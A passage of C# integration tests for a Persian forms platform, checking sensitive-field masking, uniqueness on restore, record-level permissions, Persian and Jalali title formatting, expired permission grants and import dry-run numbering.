        var ws = await FormsKit.Workspace(admin, "later-g");
        string Schema(bool sensitive) => $$"""
            {"components":[{"type":"text","key":"name","label":"نام"},
              {"type":"grid","key":"items","label":"اقلام","components":[
                {"type":"text","key":"title","label":"شرح"},
                {"type":"number","key":"price","label":"بها","sensitive":{{(sensitive ? "true" : "false")}}}]}]}
            """;
        var formId = await FormsKit.Form(admin, ws, "later-orders", Schema(sensitive: false));
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, formId), clerkId, BuiltinLevels.ContributeLevel.Id);
        var rid = (await FormsKit.Create(admin, formId, new { name = "الف", items = new[] { new { title = "میز", price = 123456789 } } }))["id"]!.GetValue<string>();
        // version 2 makes the price sensitive: the version 1 record is masked by it as its other fields would be
        var rev = (await admin.GetJson($"/api/forms/{formId}"))["draftRev"]!.GetValue<int>();
        await admin.PutJson($"/api/forms/{formId}", new { schema = JsonNode.Parse(Schema(sensitive: true)), rev });
        await admin.PostJson($"/api/forms/{formId}/publish", new { });

        var listed = (await FormsKit.List(clerk, formId))["items"]![0]!;
        Assert.DoesNotContain("123456789", listed.ToJsonString());
        Assert.Equal("••••6789", listed["data"]!["items"]![0]!["price"]!.GetValue<string>());
        Assert.Equal(["items"], listed["masked"]!.AsArray().Select(m => m!.GetValue<string>()));
        var page = await clerk.GetJson($"/api/forms/{formId}/records/{rid}");
        Assert.DoesNotContain("123456789", page["record"]!.ToJsonString());
        Assert.DoesNotContain("123456789", (await clerk.GetJson($"/api/forms/{formId}/records/{rid}/history")).ToJsonString());
        var csv = System.Text.Encoding.UTF8.GetString(await (await clerk.GetAsync($"/api/forms/{formId}/export?format=csv")).Content.ReadAsByteArrayAsync());
        Assert.DoesNotContain("123456789", csv);

        // saved back as seen, the masked cell keeps its value
        var items = page["record"]!["data"]!["items"]!.DeepClone();
        Assert.Equal(200, (int)(await Put(clerk, formId, rid, new { name = "الف (ویرایش)", items })).StatusCode);
        var stored = await Data(admin, formId, rid);
        Assert.Equal(123456789, stored["items"]![0]!["price"]!.GetValue<long>());
        Assert.Equal("الف (ویرایش)", stored["name"]!.GetValue<string>());
    }

    [DbFact]
    public async Task RestoringARecordKeepsUniqueValuesUnique()
    {
        var admin = await Admin();
        var ws = await FormsKit.Workspace(admin, "restore-u");
        var formId = await FormsKit.Form(admin, ws, "codes-u", """{"components":[{"type":"nationalCode","key":"code","label":"کد ملی","unique":true}]}""");
        var a = (await FormsKit.Create(admin, formId, new { code = "0499370899" }))["id"]!.GetValue<string>();
        Assert.True((await admin.DeleteAsync($"/api/forms/{formId}/records/{a}")).IsSuccessStatusCode);
        await FormsKit.Create(admin, formId, new { code = "0499370899" });   // the value is free while A is in the recycle bin
        var restore = await admin.PostAsJsonAsync($"/api/forms/{formId}/records/{a}/restore", new { });
        Assert.Equal(422, (int)restore.StatusCode);
        Assert.Contains("تکراری", await restore.Content.ReadAsStringAsync());
        Assert.Equal(1, Total(await FormsKit.List(admin, formId)));
        Assert.Equal(1, Total(await FormsKit.List(admin, formId, new { deleted = true })));
    }

    [DbFact]
    public async Task MyFormsListsOnlyRecordsThePersonMayRead()
    {
        var admin = await Admin();
        var (person, personId) = await User("mine_person");
        var ws = await FormsKit.Workspace(admin, "mine-t");
        var formId = await FormsKit.Form(admin, ws, "requests-m", """{"components":[{"type":"text","key":"subject","label":"موضوع"}]}""");
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, formId), personId, BuiltinLevels.Submit.Id);
        var kept = (await FormsKit.Create(person, formId, new { subject = "عادی" }))["id"]!.GetValue<string>();
        var moved = (await FormsKit.Create(person, formId, new { subject = "در بررسی" }))["id"]!.GetValue<string>();
        // the second record moves to an investigation: unique permissions without its owner
        var sid = (await admin.PostJson($"/api/forms/{formId}/records/{moved}/securable", new { }))["securableId"]!.GetValue<string>();
        await admin.PostJson($"/api/securables/{sid}/inheritance", new { action = "break", copy = false });
        Assert.Equal(404, await person.GetAsync($"/api/forms/{formId}/records/{moved}").Status());

        var recent = (await person.GetJson("/api/forms/mine"))["recent"]!.AsArray().Select(r => r!["id"]!.GetValue<string>()).ToList();
        Assert.Contains(kept, recent);
        Assert.DoesNotContain(moved, recent);
    }

    [DbFact]
    public async Task TitlesAndGroupLabelsReadAsPersianText()
    {
        var admin = await Admin();
        var ws = await FormsKit.Workspace(admin, "persian-text");
        var formId = await FormsKit.Form(admin, ws, "loans-t", """
            {"components":[{"type":"text","key":"name","label":"نام"},{"type":"currency","key":"amount","label":"مبلغ"},
              {"type":"percent","key":"rate","label":"نرخ"},{"type":"date","key":"day","label":"روز"}],
             "settings":{"titleTemplate":"{{name}} — {{amount}} — {{rate}} — {{day}}"}}
            """);
        var rid = (await FormsKit.Create(admin, formId, new { name = "تکراری آزمایشی", amount = 10000000, rate = 18.5, day = "2026-11-03" }))["id"]!.GetValue<string>();
        var title = (await admin.GetJson($"/api/forms/{formId}/records/{rid}"))["record"]!["title"]!.GetValue<string>();
        Assert.Equal("تکراری آزمایشی — ۱۰٬۰۰۰٬۰۰۰ ریال — ۱۸٫۵٪ — ۱۴۰۵/۰۸/۱۲", title);
        Assert.Equal(1, Total(await FormsKit.List(admin, formId, new { q = "10000000" })));   // still found by its digits

        var (year, month, _) = Raval.Core.Persian.Jalali.Parts(DateTime.UtcNow);
        var byMonth = (await FormsKit.List(admin, formId, new { groupBy = "$createdAt" }))["groups"]![0]!["label"]!.GetValue<string>();
        Assert.Equal(Raval.Core.Persian.Jalali.MonthNames[month - 1] + " " + Raval.Core.Persian.PersianText.ToPersianDigits(year.ToString()), byMonth);
        Assert.Equal("۱۴۰۵/۰۸/۱۲", (await FormsKit.List(admin, formId, new { groupBy = "day" }))["groups"]![0]!["label"]!.GetValue<string>());
    }

    [DbFact]
    public async Task ARecordPermissionThatHasAlreadyEndedIsRefused()
    {
        var admin = await Admin();
        var ws = await FormsKit.Workspace(admin, "validity");
        var formId = await FormsKit.Form(admin, ws, "valid-to", """{"components":[{"type":"text","key":"t","label":"t"}]}""");
        var rid = (await FormsKit.Create(admin, formId, new { t = "x" }))["id"]!.GetValue<string>();
        var sid = (await admin.PostJson($"/api/forms/{formId}/records/{rid}/securable", new { }))["securableId"]!.GetValue<string>();
        object Grant(string validTo) => new { principalType = "everyone", permissionLevelId = BuiltinLevels.ReadLevel.Id, validTo, breakInheritance = true };
        var past = await admin.PostAsJsonAsync($"/api/securables/{sid}/permissions", Grant(DateTime.UtcNow.AddDays(-25).ToString("yyyy-MM-dd")));
        Assert.Equal(400, (int)past.StatusCode);
        Assert.Contains("گذشته", await past.Content.ReadAsStringAsync());
        var today = await admin.PostAsJsonAsync($"/api/securables/{sid}/permissions", Grant(Raval.Core.Persian.Jalali.ToTehran(DateTime.UtcNow).ToString("yyyy-MM-dd")));
        Assert.Equal(200, (int)today.StatusCode);                        // a day is valid to its end
    }

    [DbFact]
    public async Task ImportDryRunsTakeNoNumbers()
    {
        var admin = await Admin();
        var ws = await FormsKit.Workspace(admin, "dry-run");
        var formId = await FormsKit.Form(admin, ws, "dry-i", """{"components":[{"type":"text","key":"name","label":"نام","required":true}]}""");
        await FormsKit.Create(admin, formId, new { name = "نخست" });   // the counter row exists
        var store = app.Services.GetRequiredService<Raval.Modules.Forms.Services.RecordStore>();
        await using var c = await app.Database.Db.OpenAsync();
        await using var tx = await c.BeginTransactionAsync();
        var dry = await store.SaveCore(tx, UserContext.System(), formId, 1, null, new JsonObject { ["name"] = "آزمایشی" },
            new RecordSaveOptions(), Raval.Modules.Forms.Services.RecordStore.SaveMode.DryRun);
        Assert.Null(dry.Number);
        // another submission can take the next number while the dry run is still open
        await using var other = await app.Database.Db.OpenAsync();
        var value = await other.ExecuteScalarAsync<long>("select value from core.counters where scope like @s for update nowait", new { s = $"form:{formId}%" });
        Assert.Equal(1, value);
        await tx.RollbackAsync();

        var csv = await FormsKit.Upload(admin, "dry.csv", System.Text.Encoding.UTF8.GetBytes("نام\nالف\nب\n"), "text/csv");
        var result = await admin.PostJson($"/api/forms/{formId}/import", new { blobId = csv, commit = false });
        Assert.Equal(2, result["valid"]!.GetValue<int>());
        var done = await admin.PostJson($"/api/forms/{formId}/import", new { blobId = csv, commit = true });
        Assert.Equal(2, done["imported"]!.GetValue<int>());
        var numbers = (await FormsKit.List(admin, formId, new { sort = "$number:asc" }))["items"]!.AsArray().Select(i => i!["number"]!.GetValue<string>()).ToList();
        Assert.Equal(3, numbers.Count);
        Assert.Equal(3, numbers.Distinct().Count());
    }
}
